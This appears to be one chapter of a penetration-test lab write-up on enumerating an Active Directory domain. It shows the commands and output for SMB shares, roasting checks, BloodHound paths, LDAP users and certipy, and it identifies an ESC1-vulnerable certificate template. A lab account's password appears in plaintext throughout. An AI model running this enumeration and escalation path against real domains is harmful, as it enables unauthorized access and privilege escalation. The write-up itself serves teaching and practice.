## SMB share enumeration

```bash
nxc smb 10.1.100.241 -u e.hills -p 'Il0vemyj0b2025!' --shares

# Result
SMB         10.1.100.241    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.1.100.241    445    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025!
SMB         10.1.100.241    445    DC01             [*] Enumerated shares
SMB         10.1.100.241    445    DC01             Share           Permissions     Type       Remark
SMB         10.1.100.241    445    DC01             -----           -----------     ----       ------
SMB         10.1.100.241    445    DC01             ADMIN$                          DISKTREE   Remote Admin
SMB         10.1.100.241    445    DC01             C$                              DISKTREE   Default share
SMB         10.1.100.241    445    DC01             Human Resources READ            DISKTREE
SMB         10.1.100.241    445    DC01             IPC$            READ            IPC        Remote IPC
SMB         10.1.100.241    445    DC01             NETLOGON        READ            DISKTREE   Logon server share
SMB         10.1.100.241    445    DC01             SYSVOL          READ            DISKTREE   Logon server share


```

> `Human Resources` stood out immediately as non-default and readable by a low-priv account —> flagged for follow-up (see [03-credential-access.md](03-credential-access.md)).

## Kerberoasting and AS-REP roasting checks

```bash
GetNPUsers.py WELCOME.local/e.hills -request -format hashcat -outputfile asrep.txt

# Result
No entries found!

GetUserSPNs.py WELCOME.local/e.hills:'Il0vemyj0b2025!' -request

# Result
No entries found!

```

This ruled out two of the most common "no object-control needed" wins early, which redirected my effort toward ACL abuse and ADCS instead.

> See [06-mistakes-and-lessons.md](06-mistakes-and-lessons.md) for a real confusion
> made at this stage between "object control" and "AS-REP roasting" —> they are
> unrelated concepts and were initially conflated.

## BloodHound data (colect data)

1. Since we already collected data at [initial access](01-initial-access.md)

2. Look for json files or zip on that directory

```bash
ls -la *.json *_*.zip[← Back to overview](00-overview.md) |

# Result
ls: cannot access '*_*.zip': No such file or directory
-rw-rw-r-- 1 user user  3346 Dec  8 12:15  20261208121445_computers.json
-rw-rw-r-- 1 user user 23785 Dec  8 12:15  20261208121445_containers.json
-rw-rw-r-- 1 user user  3312 Dec  8 12:15  20261208121445_domains.json
-rw-rw-r-- 1 user user  4024 Dec  8 12:15  20261208121445_gpos.json
-rw-rw-r-- 1 user user 87105 Dec  8 12:15  20261208121445_groups.json
-rw-rw-r-- 1 user user  7009 Dec  8 12:15  20261208121445_ous.json
-rw-rw-r-- 1 user user 29033 Dec  8 12:15  20261208121445_users.json
```

3. Upload the json files to Bloodhound UI

> In the UI -> Go to explore -> search for `E.HILLS@WELCOME.LOCAL` -> Look at `Outbound Object Control` -> found none

> The real path-finding in the BloodHound GUI:
> `a.harris` marked as Owned → Shortest Paths from Owned Principals →
> revealed `HR --(GenericAll)--> i.park --(member of)--> HELPDESK --(ForceChangePassword)--> svc_ca`.
> ![screenshot: HR --- SVC_ca](hr-svcca.png)

## LDAP user enumeration

```bash
nxc ldap 10.1.100.241 -u e.hills -p 'Il0vemyj0b2025!' --users

# Result
LDAP        10.1.100.241    389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:WELCOME.local) (signing:None) (channel binding:Never)
LDAP        10.1.100.241    389    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025!
LDAP        10.1.100.241    389    DC01             [*] Enumerated 11 domain users: WELCOME.local
LDAP        10.1.100.241    389    DC01             -Username-                    -Last PW Set-       -BadPW-  -Description-
LDAP        10.1.100.241    389    DC01             Administrator                 2025-09-13 19:24:04 0        Built-in account for administering the computer/domain
LDAP        10.1.100.241    389    DC01             Guest                         <never>             1        Built-in account for guest access to the computer/domain
LDAP        10.1.100.241    389    DC01             krbtgt                        2025-09-13 19:40:39 1        Key Distribution Center Service Account
LDAP        10.1.100.241    389    DC01             e.hills                       2025-09-13 23:41:15 0
LDAP        10.1.100.241    389    DC01             j.crickets                    2025-09-13 23:43:53 1
LDAP        10.1.100.241    389    DC01             e.blanch                      2025-09-13 23:49:13 1
LDAP        10.1.100.241    389    DC01             i.park                        2026-12-08 14:25:51 0        IT Intern
LDAP        10.1.100.241    389    DC01             j.johnson                     2025-09-13 23:58:15 1
LDAP        10.1.100.241    389    DC01             a.harris                      2025-09-13 23:59:13 0
LDAP        10.1.100.241    389    DC01             svc_ca                        2026-12-08 14:26:26 0
LDAP        10.1.100.241    389    DC01             svc_web                       2025-09-14 00:40:40 1        Web Server in Progress
```

11 domain users enumerated, including two service accounts:
`svc_ca` (badpwdcount 0) and `svc_web` (badpwdcount 1, description `Web Server in
Progress`). Descriptions were checked for stray plaintext secrets — none found this
time — but this is a standard, cheap thing to check on every engagement since
description fields are a common dumping ground for notes.

`badpwdcount` values were also noted per-user as a soft signal (not proof) of which
accounts had been interacted with/tested vs. left untouched — this later correctly
flagged `a.harris` (badpwdcount `0`) as the more likely candidate still sitting on a
default password, versus accounts with `badpwdcount 1` that may have already had a
failed login attempt against a changed password.

## ADCS enumeration

```bash
certipy find -u e.hills -p 'Il0vemyj0b2025!' -dc-ip 10.1.100.241 -vulnerable
```

First run returned inconsistent results — it reported finding 34 templates / 12
enabled, but then: `Certificate Templates: [!] Could not find any certificate
templates`. Combined with timeouts on remote registry and web-enrollment checks, this
was correctly treated as a connectivity/timing issue rather than a clean "no
vulnerabilities" result — re-running without the `-vulnerable` filter (plain `find`)
produced the full, consistent template list.

**Key template found — `Welcome-Template`:**

```
Enabled: True
Client Authentication: True
Enrollee Supplies Subject: True
Requires Manager Approval: False
Authorized Signatures Required: 0
Enrollment Rights: WELCOME.LOCAL\svc_ca, Domain Admins, Enterprise Admins
```

This shape (enrollee can set their own Subject/SAN + Client Auth EKU + no approval
required) is the textbook signature of **ESC1** — if a principal with enrollment
rights requests a cert and sets the SAN to a privileged UPN, they can authenticate
as that principal.

At this stage, `e.hills` had **no enrollment rights** on this template (only `svc_ca`,
`Domain Admins`, `Enterprise Admins` do) — so the vulnerability was noted but not yet
exploitable. This made `svc_ca` a clear target for the rest of the engagement.

---

[Next: Credential Access →](03-credential-access.md)
